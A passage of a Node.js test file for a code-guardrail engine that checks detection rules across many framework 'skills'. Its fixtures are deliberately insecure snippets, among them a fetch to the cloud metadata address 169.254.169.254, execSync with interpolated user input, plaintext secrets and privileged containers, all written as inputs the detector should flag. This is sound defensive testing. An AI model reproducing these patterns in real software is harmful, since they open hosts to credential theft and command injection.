        arguments: { code: '<button className="py-1 h-6 focus:outline-none">Save</button>' }
      }
    });
    assert.ok(visCall.result);
    const visData = JSON.parse(visCall.result.content[0].text);
    assert.ok(visData.fixCount >= 1);
  });

  await t.test('vibes telemetry should report status and toggle opt-in preferences', async () => {
    const { stdout: statusOut } = await execFileAsync(process.execPath, [CLI_PATH, 'telemetry', 'status']);
    assert.match(statusOut, /Privacy-First Telemetry Status/);
    assert.match(statusOut, /Anonymous ID/);

    const { stdout: disableOut } = await execFileAsync(process.execPath, [CLI_PATH, 'telemetry', 'disable']);
    assert.match(disableOut, /DISABLED/);

    const { stdout: enableOut } = await execFileAsync(process.execPath, [CLI_PATH, 'telemetry', 'enable']);
    assert.match(enableOut, /ENABLED/);
  });

  await t.test('Executable Skill Engine Upgrades: Per-Skill Guardrails, Language-Segmented Loading, Smart Slicing, and Auto-Routing', async () => {
    const {
      evaluateContextualSkillGuards,
      extractDeclarativeRulesFromSkill,
      extractLanguageSection,
      matchSkillsForTarget
    } = await import('./skill-rules-engine.mjs');
    const { dispatchSkillAction, extractSkillCode } = await import('./skill-dispatcher.mjs');

    // 1. Contextual File & Import Auto-Routing
    const matchedRust = matchSkillsForTarget({ filePath: 'src/main.rs', code: 'use axum::Router;' });
    assert.ok(matchedRust.includes('rust-programming-expert'), 'Should auto-route .rs + axum to rust-programming-expert');

    // 2. Per-Skill AST/Regex Guardrails (Rust unsafe without SAFETY comment & Next.js 15 sync params)
    const rustGuard = await evaluateContextualSkillGuards({
      filePath: 'src/lib.rs',
      code: 'pub fn write_ptr(p: *mut u8) { unsafe { *p = 42; } }'
    });
    assert.equal(rustGuard.passed, false);
    assert.ok(rustGuard.findings.some((f) => f.ruleId === 'RUST_UNSAFE_WITHOUT_SAFETY_DOC'));

    const nextGuard = await evaluateContextualSkillGuards({
      skill: 'nextjs-app-router-expert',
      code: 'export default function Page({ params }) { return <div>{params.id}</div>; }'
    });
    assert.equal(nextGuard.passed, false);
    assert.ok(nextGuard.findings.some((f) => f.ruleId === 'NEXT15_SYNC_PARAMS_ACCESS'));

    // 3. Dynamic Declarative Rules Extraction from SKILL.md
    const declRules = await extractDeclarativeRulesFromSkill('vue-frontend-expert');
    assert.equal(declRules.skill, 'vue-frontend-expert');
    assert.ok(declRules.declarativeMandatesCount >= 1);
    assert.ok(declRules.nfrContract.length > 10);

    // 4. Language-Segmented Skill Loading (~45%+ token reduction)
    const readEn = await dispatchSkillAction({
      skill: 'vue-frontend-expert',
      action: 'read',
      payload: { lang: 'en', stripBoilerplate: true },
      options: { recordTelemetry: false }
    });
    assert.equal(readEn.status, 'success');
    assert.ok(readEn.result.segmentedTokens < readEn.result.fullTokens * 0.7, 'Language-segmented load should reduce tokens by >30%');
    assert.ok(!readEn.result.content.includes('## Bahasa Indonesia'), 'English-segmented skill should not include Bahasa Indonesia section');

    // 5. Auto-Routed Skill Dispatch & Section-Indexed Code Extraction
    const autoDispatch = await dispatchSkillAction({
      skill: 'auto',
      action: 'verify',
      payload: { filePath: 'Dockerfile', code: 'FROM node:latest\nRUN npm ci' },
      options: { recordTelemetry: false }
    });
    assert.equal(autoDispatch.status, 'success');
    assert.equal(autoDispatch.skill, 'docker-container-expert');
    assert.ok(autoDispatch.result.skillGuards.findings.some((f) => f.ruleId === 'DOCKER_MUTABLE_LATEST_TAG'));

    const codeExtracted = await extractSkillCode('vue-frontend-expert', { query: 'Pinia' });
    assert.ok(codeExtracted.matchedBlocks >= 1);
    assert.ok(codeExtracted.blocks[0].title.length > 0);
  });

  await t.test('Tahap 1 Deepening: guardrails & auto-routing for OLAP, SBOM, Lean 4, Sync, Collab, K8s, FGA, Passkeys', async () => {
    const { evaluateContextualSkillGuards, matchSkillsForTarget, SKILL_GUARD_RULES } = await import('./skill-rules-engine.mjs');

    const deepened = [
      'olap-columnar-analytics-expert', 'sbom-supply-chain-security-expert', 'formal-theorem-verifier-lean4',
      'reactive-sync-engine-expert', 'realtime-collaboration-expert', 'kubernetes-gitops-platform-expert',
      'fga-rebac-authorization-expert', 'passkeys-webauthn-identity-expert'
    ];
    for (const skill of deepened) {
      assert.ok((SKILL_GUARD_RULES[skill] || []).length >= 2, `${skill} should expose >= 2 deterministic guard rules`);
    }

    const deepenedG8 = [
      'ai-llm-integration-expert', 'agentic-memory-architect', 'agentic-m2m-settlement',
      'agentic-micro-economy-architect', 'multi-agent-orchestration', 'api-design-expert',
      'spec-driven-development-expert', 'saas-architect', 'saas-multi-tenant', 'database-orm-expert'
    ];
    for (const skill of deepenedG8) {
      assert.ok((SKILL_GUARD_RULES[skill] || []).length >= 2, `${skill} should expose >= 2 deterministic guard rules`);
    }

    const deepenedG9 = [
      'vector-db-rag-expert', 'frontier-ai-models-expert', 'ai-prompt-engineering-expert',
      'context-window-engineer', 'llm-finops-router', 'design-system-architect',
      'ui-ux-pro-max', 'browser-automation-expert', 'browser-extension-mv3-pro', 'ecommerce-expert'
    ];
    for (const skill of deepenedG9) {
      assert.ok((SKILL_GUARD_RULES[skill] || []).length >= 2, `${skill} should expose >= 2 deterministic guard rules`);
    }

    const deepenedG10 = [
      'cloud-hosting-expert', 'cron-scheduler-expert', 'email-notification-expert',
      'file-upload-media-expert', 'agentic-coding-workflow-expert', 'ai-code-review-autonomous',
      'app-analyzer-optimizer', 'adaptive-model-cascade', 'data-visualization-expert', 'blockchain-web3-expert'
    ];
    for (const skill of deepenedG10) {
      assert.ok((SKILL_GUARD_RULES[skill] || []).length >= 2, `${skill} should expose >= 2 deterministic guard rules`);
    }

    const deepenedG11 = [
      'autonomous-tdd-debugger', 'autonomous-red-teamer', 'autonomous-api-drift-healer',
      'anti-slop', 'coderabbit', 'angular-expert',
      'chatbot-messaging-expert', 'deep-research-analyst', 'dependency-upgrade-migrator', 'composable-mach-architect'
    ];
    for (const skill of deepenedG11) {
      assert.ok((SKILL_GUARD_RULES[skill] || []).length >= 2, `${skill} should expose >= 2 deterministic guard rules`);
    }

    const deepenedG12 = [
      'desktop-electron-expert', 'firebase-security-expert', 'formal-spec-z3-verifier',
      'gemini-agent-booster', 'geospatial-maps-expert', 'github-actions-expert',
      'global-a11y-i18n-expert', 'headless-cms-expert', 'htmx-hypermedia-expert', 'js-backend-expert'
    ];
    for (const skill of deepenedG12) {
      assert.ok((SKILL_GUARD_RULES[skill] || []).length >= 2, `${skill} should expose >= 2 deterministic guard rules`);
    }

    const deepenedG13 = [
      'fullstack-expert', 'typescript-expert', 'openapi-swagger-codegen-expert',
      'payment-gateway-expert', 'pdf-document-generation-expert', 'performance-web-vitals',
      'production-ready-hardener', 'rich-text-editor-expert', 'scalability-clean-code', 'seo'
    ];
    for (const skill of deepenedG13) {
      assert.ok((SKILL_GUARD_RULES[skill] || []).length >= 2, `${skill} should expose >= 2 deterministic guard rules`);
    }

    const deepenedG14 = [
      'affective-computing-emotion-ai', 'ai-media-generation-expert', 'app-promo-media-expert',
      'apple-ecosystem-expert', 'documentation-site-expert', 'doku-mcp-server',
      'ephemeral-generative-ui-architect', 'ephemeral-wasm-sandbox-executor', 'hig', 'kv-cache-prefix-optimizer'
    ];
    for (const skill of deepenedG14) {
      assert.ok((SKILL_GUARD_RULES[skill] || []).length >= 2, `${skill} should expose >= 2 deterministic guard rules`);
    }

    const deepenedG15 = [
      'legacy-code-translator', 'living-codebase-ast-graph', 'local-slm-edge-ai-expert',
      'mcp-sampling-critic', 'modern-css-native-expert', 'monorepo-architect',
      'mpa-orchestrator', 'multimodal-spatial-video-cloner', 'mvc-expert', 'n8n-automation-expert'
    ];
    for (const skill of deepenedG15) {
      assert.ok((SKILL_GUARD_RULES[skill] || []).length >= 2, `${skill} should expose >= 2 deterministic guard rules`);
    }

    const deepenedG16 = [
      'neurosymbolic-genetic-synthesizer', 'parallel-tool-orchestrator', 'proactive-background-watcher',
      'rea-analysis-optimization', 'rea-changelog-update', 'rea-ci-tests-audit',
      'reverse-engineer-anything', 'screenshot-to-code-expert', 'self-healing-cloud-orchestrator', 'solidjs-expert'
    ];
    for (const skill of deepenedG16) {
      assert.ok((SKILL_GUARD_RULES[skill] || []).length >= 2, `${skill} should expose >= 2 deterministic guard rules`);
    }

    const deepenedG17 = [
      'brainstorming', 'prd-architect', 'session-memory-manager',
      'speculative-multi-draft-synthesizer', 'structured-output-contracts', 'svg-animation-motion-expert',
      'synthetic-data-finetuning-expert', 'test-time-compute-optimizer', 'thinking-budget-orchestrator', 'visual-ui-auditor'
    ];
    for (const skill of deepenedG17) {
      assert.ok((SKILL_GUARD_RULES[skill] || []).length >= 2, `${skill} should expose >= 2 deterministic guard rules`);
    }

    const deepenedG18 = [
      'voice-ai-realtime-agent', 'web-game-engine-expert', 'web-scraper',
      'website-design-cloner', 'wordpress-headless-expert', 'xerj-search-expert',
      'zero-tech-debt-auditor', 'zero-to-prod-orchestrator'
    ];
    for (const skill of deepenedG18) {
      assert.ok((SKILL_GUARD_RULES[skill] || []).length >= 2, `${skill} should expose >= 2 deterministic guard rules`);
    }

    const deepenedG19 = [
      'cdp-browser-debugging-expert', 'ai-cloud-sandbox-expert',
      'mcp-apps-ui-expert', 'agent-evals-benchmark-expert',
      'sovereign-id-compliance-expert'
    ];
    for (const skill of deepenedG19) {
      assert.ok((SKILL_GUARD_RULES[skill] || []).length >= 2, `${skill} should expose >= 2 deterministic guard rules`);
    }

    assert.equal(Object.keys(SKILL_GUARD_RULES).length, 183, 'All 183 skills in the entire ecosystem must be guarded');

    const expectViolation = async (params, ruleId) => {
      const res = await evaluateContextualSkillGuards(params);
      assert.ok(res.findings.some((f) => f.ruleId === ruleId), `Expected ${ruleId}, got ${res.findings.map((f) => f.ruleId).join(',') || 'none'}`);
    };
    const expectClean = async (params, ruleId) => {
      const res = await evaluateContextualSkillGuards(params);
      assert.ok(!res.findings.some((f) => f.ruleId === ruleId), `Did not expect ${ruleId}`);
    };

    await expectViolation({ filePath: 'src/q.ts', code: "import { DuckDBInstance } from '@duckdb/node-api';\nconst sql = `SELECT count(*) FROM read_parquet('x') WHERE tenant_id = '${tenantId}'`;" }, 'OLAP_INTERPOLATED_SQL_LITERAL');
    await expectClean({ filePath: 'src/q.ts', code: "import { createClient } from '@clickhouse/client';\nconst q = `SELECT hour_bucket FROM rollup WHERE tenant_id = {tenantId: UUID} LIMIT 100`;" }, 'OLAP_INTERPOLATED_SQL_LITERAL');
    await expectViolation({ skill: 'olap-columnar-analytics-expert', code: 'SELECT * FROM events FINAL;' }, 'OLAP_FINAL_WITHOUT_FILTER');

    await expectViolation({ filePath: '.github/workflows/release.yml', code: 'jobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n' }, 'SUPPLY_CHAIN_UNPINNED_ACTION');
    await expectClean({ filePath: '.github/workflows/release.yml', code: 'jobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2\n' }, 'SUPPLY_CHAIN_UNPINNED_ACTION');

    await expectViolation({ filePath: 'Spec/Ledger.lean', code: 'import Mathlib\ntheorem conserve : 1 + 1 = 2 := by\n  sorry' }, 'LEAN_SORRY_OR_ADMIT');
    await expectClean({ filePath: 'Spec/Ledger.lean', code: 'import Mathlib\ntheorem conserve (a b : Int) : a + b - b = a := by\n  omega' }, 'LEAN_SORRY_OR_ADMIT');

    await expectViolation({ filePath: 'src/sync.ts', code: "import { ShapeStream } from '@electric-sql/client';\nnew ShapeStream({ url, params: { table: 'todos', where: userFilter } });" }, 'SYNC_CLIENT_DEFINED_SHAPE_WHERE');
    await expectViolation({ filePath: 'server.ts', code: "import { Server } from '@hocuspocus/server';\nconst server = new Server({ port: 1234 });" }, 'COLLAB_UNAUTHENTICATED_HOCUSPOCUS');
    await expectClean({ filePath: 'server.ts', code: "import { Server } from '@hocuspocus/server';\nconst server = new Server({ port: 1234, async onAuthenticate({ token }) { await verify(token); } });" }, 'COLLAB_UNAUTHENTICATED_HOCUSPOCUS');

    const badDeployment = 'apiVersion: apps/v1\nkind: Deployment\nspec:\n  template:\n    spec:\n      containers:\n        - name: api\n          image: ghcr.io/acme/api:latest\n          securityContext:\n            privileged: true\n';
    await expectViolation({ filePath: 'k8s/api.yaml', code: badDeployment }, 'K8S_LATEST_IMAGE_TAG');
    await expectViolation({ filePath: 'k8s/api.yaml', code: badDeployment }, 'K8S_PRIVILEGED_CONTAINER');
    await expectViolation({ filePath: 'k8s/api.yaml', code: badDeployment }, 'K8S_WORKLOAD_MISSING_LIMITS');
    await expectViolation({ filePath: 'k8s/secret.yaml', code: 'apiVersion: v1\nkind: Secret\nmetadata:\n  name: db\nstringData:\n  password: hunter2\n' }, 'K8S_PLAINTEXT_SECRET_MANIFEST');
    await expectClean({ filePath: 'k8s/es.yaml', code: 'apiVersion: external-secrets.io/v1beta1\nkind: ExternalSecret\nspec:\n  data:\n    - secretKey: password\n' }, 'K8S_PLAINTEXT_SECRET_MANIFEST');

    await expectViolation({ filePath: 'src/authz.ts', code: "import { OpenFgaClient } from '@openfga/sdk';\nfor (const doc of docs) { await fga.check({ user, relation: 'viewer', object: doc.id }); }" }, 'FGA_CHECK_IN_LOOP');
    await expectViolation({ filePath: 'src/authz.ts', code: "import { OpenFgaClient } from '@openfga/sdk';\nconst fga = new OpenFgaClient({ apiUrl, storeId });" }, 'FGA_UNPINNED_MODEL_ID');

    await expectViolation({ filePath: 'src/passkey.ts', code: "import { verifyAuthenticationResponse } from '@simplewebauthn/server';\nawait verifyAuthenticationResponse({ response, expectedChallenge, expectedRPID: 'acme.id', credential });" }, 'WEBAUTHN_MISSING_EXPECTED_ORIGIN');
    await expectViolation({ filePath: 'src/passkey.ts', code: "import { generateAuthenticationOptions } from '@simplewebauthn/server';\nconst opts = { challenge: 'static-challenge' };" }, 'WEBAUTHN_STATIC_CHALLENGE');

    // Wave 19 (v5.1.0 Complete 183/183 Guardrail Assertions)
    await expectViolation({ filePath: 'scripts/debug-cdp.ts', code: "const args = ['--remote-debugging-address=0.0.0.0', '--remote-debugging-port=9222'];" }, 'CDP_PUBLIC_DEBUG_PORT');
    await expectClean({ filePath: 'scripts/debug-cdp.ts', code: "const args = ['--remote-debugging-address=127.0.0.1', '--remote-debugging-port=9222'];" }, 'CDP_PUBLIC_DEBUG_PORT');
    await expectViolation({ filePath: 'src/sandbox.ts', code: "import { Sandbox } from '@e2b/code-interpreter';\nconst sb = await Sandbox.create({ envs: process.env });" }, 'SANDBOX_HOST_ENV_PASSTHROUGH');
    await expectClean({ filePath: 'src/sandbox.ts', code: "import { Sandbox } from '@e2b/code-interpreter';\nconst sb = await Sandbox.create({ envs: { SANDBOX_TOKEN: scopedToken } });" }, 'SANDBOX_HOST_ENV_PASSTHROUGH');
    await expectViolation({ filePath: 'src/mcp-app.ts', code: "const uri = 'ui://vibes/audit';\nconst html = '<script src=\"https://cdn.example.com/lib.js\"></script>';" }, 'MCP_APP_EXTERNAL_CDN_SCRIPT');
    await expectClean({ filePath: 'src/mcp-app.ts', code: "const uri = 'ui://vibes/audit';\nconst html = '<script>console.error(\"self-contained\")</script>';" }, 'MCP_APP_EXTERNAL_CDN_SCRIPT');
    await expectViolation({ filePath: 'tests/eval.ts', code: 'export function gradeTrajectory() { return Math.random() > 0.5; }' }, 'EVAL_NONDETERMINISTIC_MATH_RANDOM');
    await expectClean({ filePath: 'tests/eval.ts', code: 'export function gradeTrajectory(score: number) { return score >= 0.95; }' }, 'EVAL_NONDETERMINISTIC_MATH_RANDOM');
    await expectViolation({ filePath: 'src/pdp.ts', code: "const ledger = 'pdp_consent_ledger';\nlogger.info({ nik: user.nik });" }, 'UUPDP_PLAINTEXT_NIK_LOGGING');
    await expectClean({ filePath: 'src/pdp.ts', code: "const ledger = 'pdp_consent_ledger';\nlogger.info({ subjectHash: hashId(user.id) });" }, 'UUPDP_PLAINTEXT_NIK_LOGGING');

    assert.ok(matchSkillsForTarget({ filePath: 'k8s/route.yaml', code: 'apiVersion: gateway.networking.k8s.io/v1\nkind: HTTPRoute' }).includes('kubernetes-gitops-platform-expert'));
    assert.ok(matchSkillsForTarget({ filePath: 'model.fga', code: 'model\n  schema 1.1' }).includes('fga-rebac-authorization-expert'));

    // Wave 2 Deepened Skill Guardrail Assertions
    await expectViolation({ skill: 'graphql-apollo-expert', code: '@ResolveField()\nasync posts(@Parent() u: User) { return this.prisma.post.findMany({ where: { authorId: u.id } }); }' }, 'GRAPHQL_RESOLVER_N_PLUS_ONE_QUERY');
    await expectViolation({ skill: 'biome-linter-formatter-expert', code: '{ "formatter": { "formatWithErrors": true } }' }, 'BIOME_FORMAT_WITH_ERRORS_ENABLED');
    await expectViolation({ skill: 'durable-agent-execution-expert', code: 'export async function runAgentWorkflow() { setInterval(() => {}, 1000); }' }, 'DURABLE_WORKFLOW_SETINTERVAL_POLLING');
    await expectViolation({ skill: 'computer-use-os-agent-expert', code: 'execSync(`xdotool type ${userInput}`)' }, 'CUA_DESTRUCTIVE_HOST_EXEC');
    await expectViolation({ skill: 'sse-websocket-streaming-expert', code: 'return streamSSE(c, async (stream) => { await stream.writeSSE({ data: "ok" }); });' }, 'SSE_MISSING_ACCEL_BUFFERING_HEADER');
    await expectViolation({ skill: 'micro-frontend-architect', code: 'shared: { react: { requiredVersion: "^19.0.0" } }' }, 'MFE_SHARED_REACT_WITHOUT_SINGLETON');
    await expectViolation({ skill: 'authentication-identity-expert', code: 'const digest = createHash("sha256").update(password).digest("hex");' }, 'AUTH_WEAK_PASSWORD_HASH');
    await expectViolation({ skill: 'logging-error-tracking-expert', code: 'const logger = pino({ level: "info" });' }, 'LOGGING_UNREDACTED_PII_SECRET');

    // Wave 3 (Gelombang 3) Deepened Skill Guardrail Assertions
    await expectViolation({ skill: 'data-pipeline-etl-expert', code: "{{ config(materialized = 'incremental') }}\nSELECT * FROM raw_events" }, 'ETL_INCREMENTAL_MISSING_UNIQUE_KEY');
    await expectViolation({ skill: 'search-engine-expert', code: "const sql = `SELECT * FROM products WHERE name ILIKE '%${query}%'`;" }, 'SEARCH_LEADING_WILDCARD_ILIKE');
    await expectViolation({ skill: 'graph-rag-knowledge-expert', code: "await session.run('MATCH (a)-[r*]->(b) RETURN a, b');" }, 'GRAPHRAG_UNBOUNDED_VARIABLE_HOP');
    await expectViolation({ skill: 'event-driven-architect', code: 'await db.transaction(async (tx) => { await tx.insert(orders); await kafkaProducer.send({ topic: "orders" }); });' }, 'EDA_DUAL_WRITE_BROKER_IN_DB_TX');
    await expectViolation({ skill: 'domain-driven-design-expert', code: "// src/domain/order/Order.ts\nimport { PrismaClient } from '@prisma/client';" }, 'DDD_INFRASTRUCTURE_IMPORT_IN_DOMAIN');
    await expectViolation({ skill: 'api-gateway-proxy-expert', code: "const clientIp = req.headers.get('x-forwarded-for').split(',')[0];" }, 'PROXY_SPOOFABLE_XFF_FIRST_HOP');
    await expectViolation({ skill: 'ci-cd-devops-architect', code: 'steps:\n  - run: pnpm install\n' }, 'CICD_UNFROZEN_LOCKFILE_INSTALL');
    await expectViolation({ skill: 'docker-container-expert', code: 'FROM node:22-alpine\nARG NPM_TOKEN\n' }, 'DOCKER_EXPOSED_SECRET_IN_ARG_OR_ENV');
    await expectViolation({ skill: 'feature-flag-analytics-expert', code: 'const enabled = Math.random() < rolloutPercentage;' }, 'FLAG_NON_DETERMINISTIC_MATH_RANDOM');
    await expectViolation({ skill: 'zero-trust-secret-vault', code: "const cipher = crypto.createCipheriv('aes-256-cbc', key, iv);" }, 'VAULT_WEAK_UNAUTHENTICATED_CIPHER');

    // Wave 4 (Gelombang 4) Deepened Skill Guardrail Assertions
    await expectViolation({ skill: 'error-resilience-expert', code: 'return Response.json({ error: "fail", stack: error.stack }, { status: 500 });' }, 'RESILIENCE_RAW_ERROR_STACK_IN_RESPONSE');
    await expectViolation({ skill: 'rate-limit-abuse-prevention', code: 'const rateLimitMap = new Map<string, number>();' }, 'RATELIMIT_IN_MEMORY_MAP_COUNTER');
    await expectViolation({ skill: 'async-queue-temporal-expert', code: "import { proxyActivities } from '@temporalio/workflow';\nconst rng = Math.random();" }, 'TEMPORAL_NON_DETERMINISTIC_WORKFLOW_API');
    await expectViolation({ skill: 'data-telemetry-expert', code: 'return tracer.startActiveSpan("op", async (span) => { return await doWork(); });' }, 'TELEMETRY_UNENDED_ACTIVE_SPAN');
    await expectViolation({ skill: 'logging-error-tracking-expert', code: 'logger.error(error.message);' }, 'LOGGING_ERROR_MESSAGE_ONLY_DROPPING_STACK');
    await expectViolation({ skill: 'state-management-expert', code: 'const { theme, sidebarOpen } = useUiStore();' }, 'STATE_UNSELECTED_ZUSTAND_HOOK_CALL');
    await expectViolation({ skill: 'tanstack-query-expert', code: 'useEffect(() => { fetch("/api/users").then(r => r.json()); }, []);' }, 'TANSTACK_QUERY_USEEFFECT_FETCH');
    await expectViolation({ skill: 'form-validation-expert', code: '<button type="submit">Submit</button>' }, 'FORM_SUBMIT_BUTTON_MISSING_DISABLED_GUARD');
    await expectViolation({ skill: 'pwa-offline-first-expert', code: 'const q = { query: `mutation { pushTask(task: ${JSON.stringify(doc)}) { id } }` };' }, 'PWA_UNPARAMETERIZED_SYNC_GRAPHQL_STRING');
    await expectViolation({ skill: 'compliance-gdpr-privacy-expert', code: "const bidx = crypto.createHash('sha256').update(nik).digest('hex');" }, 'PRIVACY_UNSALTED_SHA256_PII_HASH');

    // Wave 5 (Gelombang 5) Deepened Skill Guardrail Assertions
    await expectViolation({ skill: 'prompt-injection-firewall', code: 'const res = await fetch("http://169.254.169.254/latest/meta-data/");' }, 'PROMPT_FIREWALL_CLOUD_METADATA_SSRF_FETCH');
    await expectViolation({ skill: 'ai-safety-governance-expert', code: 'const cfg = { systemPurpose: "social_scoring", enabled: true };' }, 'AI_GOVERNANCE_PROHIBITED_SOCIAL_SCORING');
    await expectViolation({ skill: 'llm-observability-expert', code: 'langfuse.trace({ name: "call", input: { authorization: req.headers.authorization } });' }, 'LLM_OBS_UNSCRUBBED_API_KEY_IN_TRACE_INPUT');
    await expectViolation({ skill: 'vercel-ai-sdk-expert', code: 'const res = streamText({ model, messages, tools: { search: toolDef } });' }, 'VERCEL_AI_TOOLS_WITHOUT_MAX_STEPS');
    await expectViolation({ skill: 'pydantic-ai-expert', code: '@agent.result_validator\nasync def check(ctx, data):\n    raise ValueError("bad output")' }, 'PYDANTIC_AI_RAW_VALUE_ERROR_IN_VALIDATOR');
    await expectViolation({ skill: 'doku-payment-gateway', code: "const url = '/checkout/v1/payment';\nconst sig = crypto.createHmac('sha512', secret).update(raw).digest('base64');" }, 'DOKU_CHECKOUT_WRONG_HMAC_SHA512');
    await expectViolation({ skill: 'saas-billing', code: 'const uniqueCode = Math.floor(Math.random() * 999) + 1;' }, 'BILLING_INSECURE_MATH_RANDOM_PAYMENT_CODE');
    await expectViolation({ skill: 'e2e-testing-expert', code: 'await page.waitForTimeout(5000);' }, 'PLAYWRIGHT_ARBITRARY_WAIT_FOR_TIMEOUT');
    await expectViolation({ skill: 'property-mutation-testing-expert', code: 'const arb = fc.double({ min: 0, max: 1000 });' }, 'PROP_TEST_DOUBLE_WITHOUT_NO_NAN');
    await expectViolation({ skill: 'accessibility-testing-expert', code: '<div className="btn" onClick={handleOpen}>Open</div>' }, 'A11Y_NON_SEMANTIC_DIV_ONCLICK_WITHOUT_ROLE');

    // Wave 6 (Gelombang 6) Deepened Skill Guardrail Assertions
    await expectViolation({ skill: 'rust-programming-expert', code: 'Router::new().route("/api/v1/accounts/:id", get(handler))' }, 'RUST_LEGACY_AXUM_COLON_ROUTE_PARAM');
    await expectViolation({ skill: 'go-programming-expert', code: 'http.ListenAndServe(":8080", mux)' }, 'GO_HTTP_LISTEN_WITHOUT_TIMEOUTS');
    await expectViolation({ skill: 'python-programming-expert', code: 'async def fetch_data():\n    res = requests.get("https://example.com")' }, 'PYTHON_BLOCKING_IO_IN_ASYNC_DEF');
    await expectViolation({ skill: 'bun-runtime-expert', code: 'const rows = await sql.unsafe(`SELECT * FROM users WHERE email = ${email}`);' }, 'BUN_SQL_UNSAFE_INTERPOLATION');
    await expectViolation({ skill: 'cloudflare-workers-expert', code: 'export default { ...app, async queue(batch) {} };' }, 'CF_HONO_OBJECT_SPREAD_LOSING_FETCH');
    await expectViolation({ skill: 'wasm-edge-computing-expert', code: 'const mem = new WebAssembly.Memory({ initial: 16 });' }, 'WASM_UNBOUNDED_MEMORY_WITHOUT_MAXIMUM');
    await expectViolation({ skill: 'tauri-expert', code: '{ "permissions": ["core:default", "shell:allow-execute"] }' }, 'TAURI_CAPABILITY_DANGEROUS_SHELL_EXECUTE');
    await expectViolation({ skill: 'mobile-expo-expert', code: 'await AsyncStorage.setItem("auth_refresh_token", token);' }, 'EXPO_PLAINTEXT_ASYNC_STORAGE_TOKEN');
    await expectViolation({ skill: 'flutter-dart-expert', code: 'const factory Product({ required String id, required double price }) = _Product;' }, 'FLUTTER_DOUBLE_USED_FOR_CURRENCY');
    await expectViolation({ skill: 'web-3d-graphics-expert', code: 'renderer.setAnimationLoop(() => { const v = new THREE.Vector3(1, 2, 3); });' }, 'WEB3D_ALLOCATION_INSIDE_RENDER_LOOP');

    // Wave 7 (Gelombang 7) Deepened Skill Guardrail Assertions
    await expectViolation({ skill: 'senior-frontend', code: 'useEffect(() => {\n  const res = fetch("/api/items");\n}, []);' }, 'REACT19_NO_FETCH_IN_USEEFFECT');
    await expectViolation({ skill: 'nextjs-app-router-expert', code: 'export default function Page({ params }) { return <div>{params.id}</div>; }' }, 'NEXT15_SYNC_PARAMS_ACCESS');
    await expectViolation({ skill: 'tailwind-expert', code: '<button className="px-4 py-2 bg-blue-500 outline-none">Click</button>' }, 'TAILWIND_OUTLINE_NONE_WITHOUT_FOCUS_VISIBLE');
    await expectViolation({ skill: 'vue-frontend-expert', code: 'function update() { props.modelValue = "mutated"; }' }, 'VUE3_MUTATING_PROPS_DIRECTLY');
    await expectViolation({ skill: 'svelte-sveltekit-expert', code: '$effect(() => {\n  items = [...data.items];\n});' }, 'SVELTE5_EFFECT_SYNCING_PROPS_ANTI_PATTERN');
    await expectViolation({ skill: 'astro-framework-expert', code: '<BlogContent client:load />' }, 'ASTRO_CLIENT_LOAD_OVERUSE');
    await expectViolation({ skill: 'glsl-shader-expert', code: 'gl_FragColor = vec4(1.0);\nif (vUv.x > 0.5) { col = vec3(1.0); } else { col = vec3(0.0); }' }, 'SHADER_DIVERGENT_BRANCH_IN_FRAGMENT');
    await expectViolation({ skill: 'webxr-ar-vr-expert', code: 'hitTest.onHitTestResultObservable.add((results) => {\n  MeshBuilder.CreateBox("spawned", { size: 0.2 }, scene);\n});' }, 'WEBXR_HIT_TEST_SPAWN_WITHOUT_RESULT_CHECK');
    await expectViolation({ skill: 'post-quantum-crypto-migrator', code: 'const ecdh = crypto.createECDH("prime256v1");' }, 'PQC_INSECURE_STATIC_PRIME_ECDH');
    await expectViolation({ skill: 'supabase-security-expert', code: 'CREATE FUNCTION test_fn() RETURNS void LANGUAGE sql SECURITY DEFINER AS $$ BEGIN NULL; END; $$;' }, 'SUPABASE_SECURITY_DEFINER_WITHOUT_SEARCH_PATH');

    // Wave 8 (Gelombang 8) Deepened Skill Guardrail Assertions
    await expectViolation({ skill: 'ai-llm-integration-expert', code: 'const res = await ai.chat({ messages: [{ role: "user", content: `Hello ${req.body.name}` }] });' }, 'AI_LLM_PROMPT_INJECTION_UNSANITIZED_INTERPOLATION');
    await expectViolation({ skill: 'agentic-memory-architect', code: 'const memories = await mem0.search("recent user query");' }, 'AGENTIC_MEMORY_UNSCOPED_LOOKUP');
    await expectViolation({ skill: 'agentic-m2m-settlement', code: 'await db.query("UPDATE agent_wallets SET balance_minor = balance_minor - 500 WHERE id = $1");' }, 'M2M_SETTLEMENT_UNLOCKED_BALANCE_MUTATION');
    await expectViolation({ skill: 'agentic-micro-economy-architect', code: 'class AgentTreasury {\n  allocateBudget(amount) {\n    return amount;\n  }\n}' }, 'MICRO_ECONOMY_MISSING_KILLSWITCH');
    await expectViolation({ skill: 'multi-agent-orchestration', code: 'function dispatchSubagent(task) {\n  return execute(task);\n}' }, 'MULTI_AGENT_UNBOUNDED_SUBAGENT_RECURSION');
    await expectViolation({ skill: 'api-design-expert', code: 'res.status(500).json({ error: err.message });' }, 'API_DESIGN_RAW_ERROR_MESSAGE_LEAK');
    await expectViolation({ skill: 'spec-driven-development-expert', code: 'const body = await req.json();\nreturn save(body);' }, 'SPEC_DRIVEN_UNVALIDATED_REQUEST_BODY');
    await expectViolation({ skill: 'saas-architect', code: 'export async function GET(req) {\n  const path = "/super-admin/dashboard";\n  return serve(path);\n}' }, 'SAAS_SUPERADMIN_UNPROTECTED_SUBDOMAIN');
    await expectViolation({ skill: 'saas-multi-tenant', code: 'CREATE TABLE IF NOT EXISTS projects ( id UUID PRIMARY KEY, name TEXT NOT NULL );' }, 'SAAS_SHARED_TABLE_MISSING_TENANT_ID');
    await expectViolation({ skill: 'database-orm-expert', code: 'const users = await prisma.user.findMany({ skip: page * 20, take: 20 });' }, 'DB_DEEP_OFFSET_PAGINATION');

    // Wave 9 (Gelombang 9) Deepened Skill Guardrail Assertions
    await expectViolation({ skill: 'vector-db-rag-expert', code: 'const combinedScore = bm25Score + vectorScore;' }, 'VECTOR_RAG_NAIVE_SCORE_SUMMATION');
    await expectViolation({ skill: 'frontier-ai-models-expert', code: 'const msg = await client.messages.create({ model: "claude-sonnet-5.5-20261022", thinking: { type: "enabled" } });' }, 'FRONTIER_AI_UNBOUNDED_REASONING_BUDGET');
